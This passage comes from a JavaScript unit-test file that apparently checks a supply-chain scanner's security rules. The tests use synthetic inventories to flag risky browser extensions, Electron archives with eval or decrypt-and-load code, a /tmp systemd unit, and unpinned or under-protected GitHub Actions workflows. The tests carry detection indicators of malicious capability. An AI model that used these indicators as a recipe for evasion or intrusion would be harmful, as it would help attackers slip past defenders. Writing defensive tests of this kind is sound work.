    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("stays evaluable for a native Cargo project with no capability properties (INT-013)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-013");
    const bom = makeBom(
      [],
      [],
      [
        {
          type: "application",
          name: "cargo-plain",
          version: "config",
          "bom-ref": "urn:cdxgen:formulation:cargo:int013-plain",
          properties: [
            { name: "internal:SrcFile", value: "/tmp/Cargo.toml" },
            { name: "cdx:rust:buildTool", value: "cargo" },
            { name: "cdx:cargo:hasNativeBuild", value: "true" },
          ],
        },
      ],
    );

    // The engine reports an unevaluable rule by warning and returning no
    // findings, so the warning is the only evidence the condition threw.
    // Other warnings reach the same stream — the sandbox refuses to run git
    // on the hosted Windows runners — so only the evaluation failure counts.
    const failures = [];
    const originalWarn = console.warn;
    console.warn = (...args) => {
      const text = args.join(" ");
      if (text.includes("Failed to evaluate rule")) {
        failures.push(text);
      }
    };
    try {
      const findings = await evaluateRule(rule, bom);
      assert.strictEqual(findings.length, 0);
    } finally {
      console.warn = originalWarn;
    }
    assert.deepStrictEqual(failures, [], failures.join("; "));
  });

  await it("should detect broad host access extensions (CHE-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CHE-001");
    assert.ok(rule, "CHE-001 rule should exist");
    const bom = makeBom([
      makeChromeExtensionComponent("example-extension", "1.0.0", [
        ["cdx:chrome-extension:permissions", "<all_urls>, storage"],
      ]),
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect broad host access extension");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect web request interception permissions (CHE-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CHE-002");
    assert.ok(rule, "CHE-002 rule should exist");
    const bom = makeBom([
      makeChromeExtensionComponent("proxy-extension", "1.0.0", [
        [
          "cdx:chrome-extension:permissions",
          "storage, webRequest, webRequestBlocking",
        ],
      ]),
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect network interception risk");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should detect broad host code injection capability (CHE-006)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CHE-006");
    assert.ok(rule, "CHE-006 rule should exist");
    const bom = makeBom([
      makeChromeExtensionComponent("injector-extension", "1.0.0", [
        ["cdx:chrome-extension:hostPermissions", "*://*/*"],
        ["cdx:chrome-extension:capability:codeInjection", "true"],
        ["cdx:chrome-extension:capabilities", "network, codeInjection"],
      ]),
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect code-injection risk");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should detect AI-assistant code-injection extensions (CHE-008)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CHE-008");
    assert.ok(rule, "CHE-008 rule should exist");
    const bom = makeBom([
      makeChromeExtensionComponent("ai-assistant-extension", "1.0.0", [
        [
          "cdx:chrome-extension:hostPermissions",
          "https://chat.openai.com/*, https://claude.ai/*",
        ],
        ["cdx:chrome-extension:capability:codeInjection", "true"],
        ["cdx:chrome-extension:capabilities", "network, codeInjection"],
      ]),
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect AI assistant takeover risk");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect eval-like archived JavaScript (ASAR-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "ASAR-001");
    assert.ok(rule, "ASAR-001 rule should exist");
    const bom = makeBom([
      {
        type: "file",
        name: "main.js",
        "bom-ref": "file:/tmp/app.asar#/main.js",
        properties: [
          { name: "cdx:file:kind", value: "asar-entry" },
          { name: "internal:SrcFile", value: "/tmp/app.asar" },
          { name: "cdx:asar:path", value: "main.js" },
          { name: "cdx:asar:js:hasEval", value: "true" },
        ],
      },
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect ASAR eval signal");
    assert.strictEqual(findings[0].ruleId, "ASAR-001");
  });

  await it("should detect archived JavaScript with network plus local access (ASAR-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "ASAR-002");
    assert.ok(rule, "ASAR-002 rule should exist");
    const bom = makeBom([
      {
        type: "file",
        name: "main.js",
        "bom-ref": "file:/tmp/app.asar#/main.js",
        properties: [
          { name: "cdx:file:kind", value: "asar-entry" },
          { name: "internal:SrcFile", value: "/tmp/app.asar" },
          { name: "cdx:asar:path", value: "main.js" },
          { name: "cdx:asar:js:capability:network", value: "true" },
          { name: "cdx:asar:js:capability:fileAccess", value: "true" },
          { name: "cdx:asar:js:networkIndicators", value: "fetch(dynamic)" },
        ],
      },
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect ASAR capability overlap");
    assert.strictEqual(findings[0].ruleId, "ASAR-002");
  });

  await it("should detect ASAR integrity mismatches (ASAR-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "ASAR-003");
    assert.ok(rule, "ASAR-003 rule should exist");
    const bom = makeBom([
      {
        type: "file",
        name: "settings.json",
        "bom-ref": "file:/tmp/app.asar#/settings.json",
        properties: [
          { name: "cdx:file:kind", value: "asar-entry" },
          { name: "internal:SrcFile", value: "/tmp/app.asar" },
          { name: "cdx:asar:path", value: "settings.json" },
          { name: "cdx:asar:declaredIntegrityHash", value: "00" },
          { name: "cdx:asar:integrityVerified", value: "false" },
        ],
      },
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect ASAR integrity mismatch");
    assert.strictEqual(findings[0].ruleId, "ASAR-003");
  });

  await it("should detect embedded install scripts from ASAR-derived npm components (ASAR-004)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "ASAR-004");
    assert.ok(rule, "ASAR-004 rule should exist");
    const bom = makeBom([
      makeComponent("sketchy-addon", "0.1.0", [
        ["internal:SrcFile", "/tmp/app.asar#/package-lock.json"],
        ["cdx:npm:hasInstallScript", "true"],
        ["cdx:npm:risky_scripts", "preinstall"],
      ]),
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect embedded ASAR install scripts",
    );
    assert.strictEqual(findings[0].ruleId, "ASAR-004");
  });

  await it("should detect failed Electron ASAR signing verification (ASAR-005)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "ASAR-005");
    assert.ok(rule, "ASAR-005 rule should exist");
    const bom = makeBom([
      {
        type: "application",
        name: "signed-app.asar",
        "bom-ref": "file:/tmp/Signed.app/Contents/Resources/app.asar",
        properties: [
          { name: "cdx:file:kind", value: "asar-archive" },
          {
            name: "internal:SrcFile",
            value: "/tmp/Signed.app/Contents/Resources/app.asar",
          },
          { name: "cdx:asar:hasSigningMetadata", value: "true" },
          { name: "cdx:asar:signingAlgorithm", value: "SHA256" },
          { name: "cdx:asar:signingDeclaredHash", value: "deadbeef" },
          { name: "cdx:asar:signingSource", value: "Info.plist" },
          { name: "cdx:asar:signingScope", value: "header-only" },
          { name: "cdx:asar:signingVerified", value: "false" },
        ],
      },
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect failed ASAR signing");
    assert.strictEqual(findings[0].ruleId, "ASAR-005");
  });

  await it("should detect opaque data shipped with decrypt-and-load code (ASAR-006)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "ASAR-006");
    assert.ok(rule, "ASAR-006 rule should exist");
    const archive = (executionIndicators, hasOpaqueEntries) =>
      makeBom([
        {
          type: "application",
          name: "sealed-app.asar",
          "bom-ref": "file:/tmp/app.asar",
          properties: [
            { name: "cdx:file:kind", value: "asar-archive" },
            { name: "internal:SrcFile", value: "/tmp/app.asar" },
            {
              name: "cdx:asar:executionIndicators",
              value: executionIndicators,
            },
            ...(hasOpaqueEntries
              ? [
                  { name: "cdx:asar:hasOpaqueEntries", value: "true" },
                  { name: "cdx:asar:opaqueEntryCount", value: "1" },
                ]
              : []),
          ],
        },
      ]);
    const indicators = "child-process, decrypt-near-wasm-load";
    const findings = await evaluateRule(rule, archive(indicators, true));
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].ruleId, "ASAR-006");
    for (const bom of [
      archive(indicators, false),
      archive("child-process", true),
    ]) {
      assert.strictEqual((await evaluateRule(rule, bom)).length, 0);
    }
  });

  await it("should return empty findings when no components match", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-001");

    const bom = makeBom([]);
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 0, "No components means no findings");
  });

  await it("should detect unprotected BitLocker drive (OBOM-WIN-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-001");
    assert.ok(rule, "OBOM-WIN-001 rule should exist");

    const bom = makeBom([
      makeComponent("disk-c", "C:", [
        ["cdx:osquery:category", "windows_bitlocker_info"],
        ["protection_status", "0"],
        ["encryption_method", "XTS-AES 128"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect disabled BitLocker protection",
    );
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("reports the encryption method and protector types of an unprotected BitLocker drive (OBOM-WIN-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-WIN-001");
    // The windows_bitlocker_info query selects the encryption method as the
    // description, and osquery 5.24.0 adds the protector types.
    const bom = makeBom([
      {
        ...makeComponent("disk-d", "D:", [
          ["cdx:osquery:category", "windows_bitlocker_info"],
          ["protection_status", "0"],
          ["percentage_encrypted", "100"],
          ["protector_types", "EXTERNAL_KEY,NUMERIC_PASSWORD"],
        ]),
        description: "XTS_AES_256",
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].evidence.encryptionMethod, "XTS_AES_256");
    assert.strictEqual(
      findings[0].evidence.protectorTypes,
      "EXTERNAL_KEY,NUMERIC_PASSWORD",
    );
  });

  await it("should detect a snap installed in devmode confinement (OBOM-LNX-023)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-023");
    assert.ok(rule, "OBOM-LNX-023 rule should exist");

    const snap = (name, confinement) => ({
      type: "application",
      name,
      version: "1.0",
      purl: `pkg:snap/${name}@1.0`,
      "bom-ref": `pkg:snap/${name}@1.0`,
      properties: [
        { name: "cdx:osquery:category", value: "snap_packages" },
        { name: "cdx:snap:confinement", value: confinement },
        { name: "cdx:snap:revision", value: "7" },
        { name: "grade", value: "devel" },
      ],
    });
    const bom = makeBom([
      snap("in-development", "devmode"),
      snap("hello", "strict"),
      snap("code", "classic"),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1, "only the devmode snap is flagged");
    assert.strictEqual(findings[0].severity, "medium");
    assert.match(findings[0].message, /in-development/);
    assert.match(findings[0].message, /revision 7/);
    assert.strictEqual(findings[0].evidence.confinement, "devmode");
  });

  await it("should detect suspicious Linux systemd unit path (OBOM-LNX-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "OBOM-LNX-001");
    assert.ok(rule, "OBOM-LNX-001 rule should exist");

    const bom = makeBom([
      {
        type: "data",
        name: "evil.service",
        version: "",
        description: "",
        purl: "pkg:swid/evil-service",
        "bom-ref": "pkg:swid/evil-service",
        properties: [
          { name: "cdx:osquery:category", value: "systemd_units" },
          { name: "fragment_path", value: "/tmp/evil.service" },
          { name: "source_path", value: "/tmp/evil.service" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect systemd unit from temp path");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect hidden Unicode in workflow files (CI-009)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-009");
    assert.ok(rule, "CI-009 rule should exist");

    const bom = makeBom(
      [],
      [
        {
          "bom-ref": "workflow-1",
          properties: [
            { name: "cdx:github:workflow:name", value: "release" },
            {
              name: "cdx:github:workflow:file",
              value: ".github/workflows/release.yml",
            },
            { name: "cdx:github:workflow:hasHiddenUnicode", value: "true" },
            {
              name: "cdx:github:workflow:hiddenUnicodeCodePoints",
              value: "U+202E",
            },
            {
              name: "cdx:github:workflow:hiddenUnicodeLineNumbers",
              value: "4",
            },
            {
              name: "cdx:github:workflow:hiddenUnicodeInComments",
              value: "true",
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect hidden Unicode workflow");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect external reusable workflows inheriting secrets (CI-011)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-011");
    assert.ok(rule, "CI-011 rule should exist");

    const bom = makeBom(
      [],
      [],
      [
        {
          type: "application",
          name: "release.yml",
          version: "main",
          purl: "pkg:github/octo-org/reusable-release/release.yml@main",
          "bom-ref": "pkg:github/octo-org/reusable-release/release.yml@main",
          properties: [
            {
              name: "cdx:github:workflow:file",
              value: ".github/workflows/release.yml",
            },
            {
              name: "cdx:github:reusableWorkflow:uses",
              value:
                "octo-org/reusable-release/.github/workflows/release.yml@main",
            },
            {
              name: "cdx:github:reusableWorkflow:isExternal",
              value: "true",
            },
            {
              name: "cdx:github:reusableWorkflow:secretsInherit",
              value: "true",
            },
            {
              name: "cdx:github:reusableWorkflow:isShaPinned",
              value: "false",
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect risky reusable workflow");
    assert.ok(findings[0].message.includes("inherits caller secrets"));
  });

  await it("should not flag a mutable reusable workflow call when the repository keeps an actions lockfile (CI-012)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-012");
    assert.ok(rule, "CI-012 rule should exist");

    // A reusable workflow call is never a lockfile entry, so CI-012 hands the
    // lockfile-present case to CI-027 and keeps covering the other repositories.
    const makeReusableWorkflowBom = (lockfilePresent) =>
      makeBom(
        [],
        [],
        [
          {
            type: "application",
            name: "release.yml",
            version: "main",
            purl: "pkg:github/octo-org/reusable-release/release.yml@main",
            "bom-ref": "pkg:github/octo-org/reusable-release/release.yml@main",
            properties: [
              {
                name: "cdx:github:workflow:file",
                value: ".github/workflows/release.yml",
              },
              {
                name: "cdx:github:reusableWorkflow:uses",
                value:
                  "octo-org/reusable-release/.github/workflows/release.yml@main",
              },
              {
                name: "cdx:github:reusableWorkflow:isExternal",
                value: "true",
              },
              {
                name: "cdx:github:reusableWorkflow:isShaPinned",
                value: "false",
              },
              ...(lockfilePresent
                ? [
                    {
                      name: "cdx:github:workflow:lockfilePresent",
                      value: "true",
                    },
                  ]
                : []),
            ],
          },
        ],
      );

    const lockedFindings = await evaluateRule(
      rule,
      makeReusableWorkflowBom(true),
    );
    assert.strictEqual(
      lockedFindings.length,
      0,
      "A reusable workflow call in a locked repository should not trigger CI-012",
    );

    const unlockedFindings = await evaluateRule(
      rule,
      makeReusableWorkflowBom(false),
    );
    assert.ok(
      unlockedFindings.length > 0,
      "A mutable reusable workflow call without a lockfile should still trigger CI-012",
    );
    assert.strictEqual(unlockedFindings[0].severity, "medium");
  });

  await it("should detect a mutable reusable workflow call in a locked repository (CI-027)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-027");
    assert.ok(rule, "CI-027 rule should exist");

    const makeReusableWorkflowBom = (lockfilePresent) =>
      makeBom(
        [],
        [],
        [
          {
            type: "application",
            name: "release.yml",
            version: "main",
            purl: "pkg:github/octo-org/reusable-release/release.yml@main",
            "bom-ref": "pkg:github/octo-org/reusable-release/release.yml@main",
            properties: [
              {
                name: "cdx:github:workflow:file",
                value: ".github/workflows/release.yml",
              },
              {
                name: "cdx:github:reusableWorkflow:uses",
                value:
                  "octo-org/reusable-release/.github/workflows/release.yml@main",
              },
              {
                name: "cdx:github:reusableWorkflow:isShaPinned",
                value: "false",
              },
              {
                name: "cdx:github:reusableWorkflow:ref",
                value: "main",
              },
              ...(lockfilePresent
                ? [
                    {
                      name: "cdx:github:workflow:lockfilePresent",
                      value: "true",
                    },
                  ]
                : []),
            ],
          },
        ],
      );

    const lockedFindings = await evaluateRule(
      rule,
      makeReusableWorkflowBom(true),
    );
    assert.ok(
      lockedFindings.length > 0,
      "The actions lockfile does not cover reusable workflow calls, so CI-027 should fire",
    );
    assert.strictEqual(lockedFindings[0].severity, "medium");
    assert.ok(lockedFindings[0].message.includes("actions lockfile"));

    const unlockedFindings = await evaluateRule(
      rule,
      makeReusableWorkflowBom(false),
    );
    assert.strictEqual(
      unlockedFindings.length,
      0,
      "Without a lockfile the mutable call belongs to CI-012, not CI-027",
    );
  });

  await it("should detect an unlocked reference in an onboarded workflow (CI-025)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-025");
    assert.ok(rule, "CI-025 rule should exist");

    const makeActionBom = (isLocked) =>
      makeBom([
        makeComponent("example-org/new-helper", "v1.0.0", [
          ["cdx:github:action:uses", "example-org/new-helper@v1.0.0"],
          ["cdx:github:action:versionPinningType", "tag"],
          ["cdx:github:action:isShaPinned", "false"],
          ["cdx:github:action:isLocked", isLocked],
          ["cdx:github:workflow:lockfileOnboarded", "true"],
          ["cdx:github:workflow:lockfilePresent", "true"],
          ["cdx:github:workflow:file", ".github/workflows/deploy.yml"],
        ]),
      ]);

    const findings = await evaluateRule(rule, makeActionBom("false"));
    assert.ok(
      findings.length > 0,
      "An onboarded workflow running an unlocked action should trigger CI-025",
    );
    assert.strictEqual(findings[0].severity, "high");
    assert.ok(findings[0].message.includes("no actions lockfile entry"));

    const lockedFindings = await evaluateRule(rule, makeActionBom("true"));
    assert.strictEqual(
      lockedFindings.length,
      0,
      "A locked action in an onboarded workflow should not trigger CI-025",
    );
  });

  await it("should detect a workflow the actions lockfile leaves out (CI-026)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-026");
    assert.ok(rule, "CI-026 rule should exist");

    const makeWorkflow = (file, onboarded, readable = undefined) => ({
      "bom-ref": `urn:cdxgen:workflow:${file}`,
      uid: `urn:cdxgen:workflow:${file}`,
      name: file,
      properties: [
        { name: "cdx:github:workflow:file", value: file },
        { name: "cdx:github:workflow:lockfilePresent", value: "true" },
        { name: "cdx:github:workflow:lockfileOnboarded", value: onboarded },
        ...(readable
          ? [{ name: "cdx:github:workflow:lockfileReadable", value: readable }]
          : []),
      ],
    });

    const findings = await evaluateRule(
      rule,
      makeBom(
        [],
        [
          makeWorkflow(".github/workflows/deploy.yml", "true"),
          makeWorkflow(".github/workflows/legacy.yml", "false"),
        ],
      ),
    );
    assert.strictEqual(
      findings.length,
      1,
      "CI-026 should fire on the unonboarded workflow only",
    );
    assert.ok(
      findings[0].message.includes(".github/workflows/legacy.yml"),
      "The finding should name the unonboarded workflow",
    );

    const onboardedFindings = await evaluateRule(
      rule,
      makeBom([], [makeWorkflow(".github/workflows/deploy.yml", "true")]),
    );
    assert.strictEqual(
      onboardedFindings.length,
      0,
      "An onboarded workflow should not trigger CI-026",
    );

    const unreadableFindings = await evaluateRule(
      rule,
      makeBom(
        [],
        [makeWorkflow(".github/workflows/broken.yml", "false", "false")],
      ),
    );
    assert.strictEqual(
      unreadableFindings.length,
      0,
      "An unreadable lockfile is CI-028's finding, not CI-026's",
    );
  });

  await it("should detect an unreadable actions lockfile (CI-028)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-028");
    assert.ok(rule, "CI-028 rule should exist");

    const bom = makeBom(
      [],
      [
        {
          "bom-ref": "urn:cdxgen:workflow:deploy",
          uid: "urn:cdxgen:workflow:deploy",
          name: "deploy.yml",
          properties: [
            {
              name: "cdx:github:workflow:file",
              value: ".github/workflows/deploy.yml",
            },
            { name: "cdx:github:workflow:lockfilePresent", value: "true" },
            { name: "cdx:github:workflow:lockfileOnboarded", value: "false" },
            { name: "cdx:github:workflow:lockfileReadable", value: "false" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "An unreadable or unsupported lockfile should trigger CI-028",
    );
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("stays evaluable for a workflow without lockfile properties (CI-028)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-028");
    const bom = makeBom(
      [],
      [
        {
          "bom-ref": "urn:cdxgen:workflow:plain",
          uid: "urn:cdxgen:workflow:plain",
          name: "ci.yml",
          properties: [
            {
              name: "cdx:github:workflow:file",
              value: ".github/workflows/ci.yml",
            },
          ],
        },
      ],
    );

    // The engine reports an unevaluable rule by warning and returning no
    // findings, so the warning is the only evidence the condition threw.
    const failures = [];
    const originalWarn = console.warn;
    console.warn = (...args) => {
      const text = args.join(" ");
      if (text.includes("Failed to evaluate rule")) {
        failures.push(text);
      }
    };
    try {
      const findings = await evaluateRule(rule, bom);
      assert.strictEqual(findings.length, 0);
    } finally {
      console.warn = originalWarn;
    }
    assert.deepStrictEqual(failures, [], failures.join("; "));
  });

  await it("detects a missing lock entry in a workflow parsed with its lockfile (CI-025)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-025");
    assert.ok(rule, "CI-025 rule should exist");

    const bom = makeBomFromActionsLockFixture("drift-missing-pin");
    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "The parser should mark the uncovered reference unlocked and CI-025 should fire",
    );
    assert.strictEqual(findings[0].severity, "high");
    assert.ok(
      findings.every((finding) =>
        finding.message.includes("example-org/new-helper@v1.0.0"),
      ),
      "The finding should name the uncovered reference",
    );
  });

  await it("raises no findings from any lockfile or pinning rule for a fully onboarded workflow", async () => {
    const rules = await builtInRules();
    const bom = makeBomFromActionsLockFixture("drift-clean");
    // Every rule whose selector reads a lock or pinning property must stay
    // silent on a fully onboarded fixture, so the sweep selects the rules by
    // their condition instead of by id and a future rule joins it for free.
    const LOCK_PINNING_MARKERS = [
      "cdx:github:action:isShaPinned",
      "cdx:github:action:versionPinningType",
      "cdx:github:action:isLocked",
      "cdx:github:reusableWorkflow:isShaPinned",
      "cdx:github:workflow:lockfilePresent",
      "cdx:github:workflow:lockfileOnboarded",
      "cdx:github:workflow:lockfileReadable",
    ];
    const pinningRules = rules.filter((rule) => {
      const selector = [rule.condition, ...Object.values(rule.variables || {})]
        .filter(Boolean)
        .join("\n");
      return LOCK_PINNING_MARKERS.some((marker) => selector.includes(marker));
    });
    assert.ok(
      pinningRules.length >= 8,
      `The sweep should select every lockfile and pinning rule, found ${pinningRules.length}`,
    );
    for (const rule of pinningRules) {
      const findings = await evaluateRule(rule, bom);
      assert.deepStrictEqual(
        findings,
        [],
        `${rule.id} should stay silent when every reference of the onboarded workflow has a lock entry`,
      );
    }
  });

  await it("detects a workflow left out of a parsed lockfile (CI-026)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-026");
    assert.ok(rule, "CI-026 rule should exist");

    const bom = makeBomFromActionsLockFixture("drift-unonboarded-workflow");
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      1,
      "CI-026 should fire on the workflow without a pin list only",
    );
    assert.ok(
      findings[0].message.includes(".github/workflows/legacy.yml"),
      "The finding should name the unonboarded workflow",
    );
    const unPinned = await evaluateRule(
      rules.find((r) => r.id === "CI-025"),
      bom,
    );
    assert.deepStrictEqual(
      unPinned,
      [],
      "The unonboarded workflow is CI-026's finding; CI-025 needs an onboarded workflow",
    );
  });

  await it("detects an unsupported lockfile version in a parsed workflow (CI-028)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-028");
    assert.ok(rule, "CI-028 rule should exist");

    const bom = makeBomFromActionsLockFixture("invalid-future-version");
    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "An unsupported lockfile version should trigger CI-028 on the parsed BOM",
    );
    assert.strictEqual(findings[0].severity, "high");
    const missingEntry = await evaluateRule(
      rules.find((r) => r.id === "CI-025"),
      bom,
    );
    assert.deepStrictEqual(
      missingEntry,
      [],
      "An unreadable lockfile has no onboarded workflows, so CI-025 stays silent",
    );
  });

  await it("detects a mutable reusable workflow call in a parsed locked repository (CI-027)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-027");
    assert.ok(rule, "CI-027 rule should exist");

    const bom = makeBomFromActionsLockFixture("reusable-workflow-call");
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      1,
      "CI-027 should fire on the job-level reusable workflow call only",
    );
    assert.strictEqual(findings[0].severity, "medium");
    assert.ok(
      findings[0].message.includes(
        "octo-org/reusable-release/.github/workflows/release.yml@main",
      ),
      "The finding should name the mutable reusable workflow call",
    );
    const coveredSteps = await evaluateRule(
      rules.find((r) => r.id === "CI-025"),
      bom,
    );
    assert.deepStrictEqual(
      coveredSteps,
      [],
      "Every step-level reference of the onboarded workflow has a lock entry, so CI-025 stays silent",
    );
    const mutableCalls = await evaluateRule(
      rules.find((r) => r.id === "CI-012"),
      bom,
    );
    assert.deepStrictEqual(
      mutableCalls,
      [],
      "The lockfile-present case belongs to CI-027, so CI-012 stays silent",
    );
    const unonboarded = await evaluateRule(
      rules.find((r) => r.id === "CI-026"),
      bom,
    );
    assert.deepStrictEqual(
      unonboarded,
      [],
      "The lockfile onboards the workflow, so CI-026 stays silent",
    );
  });

  await it("detects a GitHub App private key stored in Actions secrets (CI-029)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-029");
    assert.ok(rule, "CI-029 rule should exist");

    const bom = makeBomFromWorkflowFixture("app-token-stored-key.yml");
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      1,
      "A workflow whose job reads the app key from the secrets context should trigger CI-029",
    );
    assert.strictEqual(findings[0].severity, "low");
    assert.ok(
      findings[0].location.file.endsWith("app-token-stored-key.yml"),
      "The finding should point at the workflow file",
    );
    assert.ok(
      findings[0].message.includes("job(s) 'from-dot,from-bracket'"),
      "The finding should name the jobs that hold the stored key",
    );

    const federatedBom = makeBomFromWorkflowFixture("app-token-federated.yml");
    assert.deepStrictEqual(
      await evaluateRule(rule, federatedBom),
      [],
      "A federated step without a stored key should not trigger CI-029",
    );
  });

  await it("names only the stored key job when two jobs share one action ref", async () => {
    const rules = await builtInRules();
    const bom = makeBomFromWorkflowFixture("app-token-mixed-jobs.yml");
    const workflows = bom.formulation[0].workflows;
    const propertyValue = (name) =>
      workflows[0].properties.find((property) => property.name === name)?.value;
    assert.strictEqual(
      propertyValue("cdx:github:workflow:appTokenStoredKeyJobs"),
      "two",
      "The stored key list must name job two only",
    );
    assert.strictEqual(
      propertyValue("cdx:github:workflow:appTokenFederatedJobs"),
      "one",
      "The federated list must name job one only",
    );

    const storedKeyFindings = await evaluateRule(
      rules.find((r) => r.id === "CI-029"),
      bom,
    );
    assert.strictEqual(storedKeyFindings.length, 1);
    assert.ok(
      storedKeyFindings[0].message.includes("job(s) 'two'"),
      "The CI-029 finding must name job two and not job one",
    );
    assert.deepStrictEqual(
      await evaluateRule(
        rules.find((r) => r.id === "CI-030"),
        bom,
      ),
      [],
      "The workflow has no high-risk trigger, so CI-030 stays silent",
    );
  });

  await it("stays evaluable for a workflow without app token properties (CI-029 to CI-031)", async () => {
    const rules = await builtInRules();
    const bom = makeBom(
      [],
      [
        {
          "bom-ref": "urn:cdxgen:workflow:plain",
          uid: "urn:cdxgen:workflow:plain",
          name: "ci.yml",
          properties: [
            {
              name: "cdx:github:workflow:file",
              value: ".github/workflows/ci.yml",
            },
          ],
        },
      ],
    );
    for (const ruleId of ["CI-029", "CI-030", "CI-031"]) {
      const rule = rules.find((r) => r.id === ruleId);
      assert.ok(rule, `${ruleId} rule should exist`);
      assert.deepStrictEqual(
        await evaluateRule(rule, bom),
        [],
        `${ruleId} should stay silent on a workflow without app token properties`,
      );
      // The engine reports an unevaluable rule by warning and returning no
      // findings, so the warning is the only evidence the condition threw.
      const failures = await evaluationFailures(rule, bom);
      assert.deepStrictEqual(
        failures,
        [],
        `${ruleId} failed to evaluate on a workflow without app token properties`,
      );
    }
  });

  await it("detects an OIDC app token behind a high-risk trigger (CI-030)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-030");
    assert.ok(rule, "CI-030 rule should exist");

    const bom = makeBomFromWorkflowFixture("app-token-federated-high-risk.yml");
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(
      findings.length,
      1,
      "A pull_request_target workflow whose job requests the app token through OIDC should trigger CI-030",
    );
    assert.strictEqual(findings[0].severity, "medium");
    assert.ok(
      findings[0].location.file.endsWith("app-token-federated-high-risk.yml"),
      "The finding should point at the workflow file",
    );
    assert.ok(
      findings[0].message.includes("job(s) 'oidc-on-pr-target'"),
      "The finding should name the federated job",
    );

    assert.deepStrictEqual(
      await evaluateRule(
        rule,
        makeBomFromWorkflowFixture("app-token-federated.yml"),
      ),
      [],
      "A federated workflow without a high-risk trigger should not trigger CI-030",
    );
    assert.deepStrictEqual(
      await evaluateRule(
        rule,
        makeBomFromWorkflowFixture("app-token-federation-pr-target.yml"),
      ),
      [],
      "A high-risk workflow without a federated step should not trigger CI-030",
    );
  });

  await it("detects an OIDC app token behind issue_comment and workflow_run (CI-030)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "CI-030");
    for (const slug of ["issue-comment", "workflow-run"]) {
      const findings = await evaluateRule(
        rule,
        makeBomFromWorkflowFixture(`app-token-federated-${slug}.yml`),
      );
